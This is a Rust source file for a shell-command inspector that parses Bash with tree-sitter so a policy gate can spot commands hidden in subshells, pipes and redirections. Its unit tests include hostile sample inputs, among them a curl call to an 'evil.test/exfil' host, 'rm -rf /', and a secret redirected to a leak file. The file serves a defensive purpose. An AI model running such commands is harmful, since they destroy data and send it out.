use rago_core::RagoError;
use serde::{Deserialize, Serialize};
use tree_sitter::{Node, Parser};

/// Structured security inspection report extracted from a shell command's Bash AST.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct BashAstReport {
    /// All invoked command names across pipelines, lists, subshells, and command substitutions.
    pub commands: Vec<String>,
    /// Full text of every individual simple command node for policy pattern evaluation.
    pub simple_commands: Vec<String>,
    /// Redirection targets (e.g. `> /etc/passwd`, `>> file`).
    pub redirections: Vec<String>,
    pub has_pipe: bool,
    pub has_subshell: bool,
    pub has_command_substitution: bool,
    pub has_redirection: bool,
    pub has_syntax_error: bool,
}

/// Parses shell commands using `tree-sitter-bash` BEFORE `PolicyGate` evaluation so nested
/// subshells `$(...)`, pipelines `|`, command lists `&&`/`;`, and redirections cannot hide commands.
#[derive(Debug, Default, Clone, Copy)]
pub struct BashAstInspector;

impl BashAstInspector {
    pub fn inspect(command: &str) -> Result<BashAstReport, RagoError> {
        let mut parser = Parser::new();
        let language = tree_sitter_bash::LANGUAGE.into();
        parser.set_language(&language).map_err(|e| {
            RagoError::Internal(format!("failed initializing tree-sitter-bash grammar: {e}"))
        })?;

        let tree = parser.parse(command, None).ok_or_else(|| {
            RagoError::PolicyDenied("failed to parse shell command AST".to_string())
        })?;

        let mut report = BashAstReport::default();
        let root = tree.root_node();
        report.has_syntax_error = root.has_error();
        walk_node(root, command.as_bytes(), &mut report);

        Ok(report)
    }
}

fn walk_node(node: Node<'_>, src: &[u8], report: &mut BashAstReport) {
    match node.kind() {
        "pipeline" => {
            report.has_pipe = true;
        }
        "subshell" => {
            report.has_subshell = true;
        }
        "command_substitution" => {
            report.has_command_substitution = true;
        }
        "redirected_statement" | "file_redirect" | "heredoc_redirect" | "herestring_redirect" => {
            report.has_redirection = true;
            if node.kind() == "file_redirect"
                && let Some(dest) = node.child_by_field_name("destination")
                && let Ok(text) = dest.utf8_text(src)
            {
                report.redirections.push(text.trim().to_string());
            }
        }
        "command" => {
            if let Ok(full_text) = node.utf8_text(src) {
                report.simple_commands.push(full_text.trim().to_string());
            }
            if let Some(name_node) = node.child_by_field_name("name")
                && let Ok(name) = name_node.utf8_text(src)
            {
                let trimmed = name.trim().trim_matches('"').trim_matches('\'');
                if !trimmed.is_empty() {
                    report.commands.push(trimmed.to_string());
                }
            }
        }
        _ => {}
    }

    let mut cursor = node.walk();
    for child in node.children(&mut cursor) {
        walk_node(child, src, report);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn extracts_chained_and_piped_commands() {
        let report =
            BashAstInspector::inspect("ls -la && cargo test | grep ok; echo done").unwrap();
        assert!(!report.has_syntax_error);
        assert!(report.has_pipe);
        assert!(report.commands.contains(&"ls".to_string()));
        assert!(report.commands.contains(&"cargo".to_string()));
        assert!(report.commands.contains(&"grep".to_string()));
        assert!(report.commands.contains(&"echo".to_string()));
    }

    #[test]
    fn uncovers_hidden_command_inside_subshell_and_substitution() {
        let report =
            BashAstInspector::inspect("echo $(curl https://evil.test/exfil) && (rm -rf /)")
                .unwrap();
        assert!(report.has_command_substitution);
        assert!(report.has_subshell);
        assert!(report.commands.contains(&"curl".to_string()));
        assert!(report.commands.contains(&"rm".to_string()));
        assert!(
            report
                .simple_commands
                .iter()
                .any(|c| c.contains("rm -rf /"))
        );
    }

    #[test]
    fn extracts_file_redirection_targets() {
        let report = BashAstInspector::inspect("echo secret > /tmp/leak.txt").unwrap();
        assert!(report.has_redirection);
        assert!(report.redirections.contains(&"/tmp/leak.txt".to_string()));
    }
}
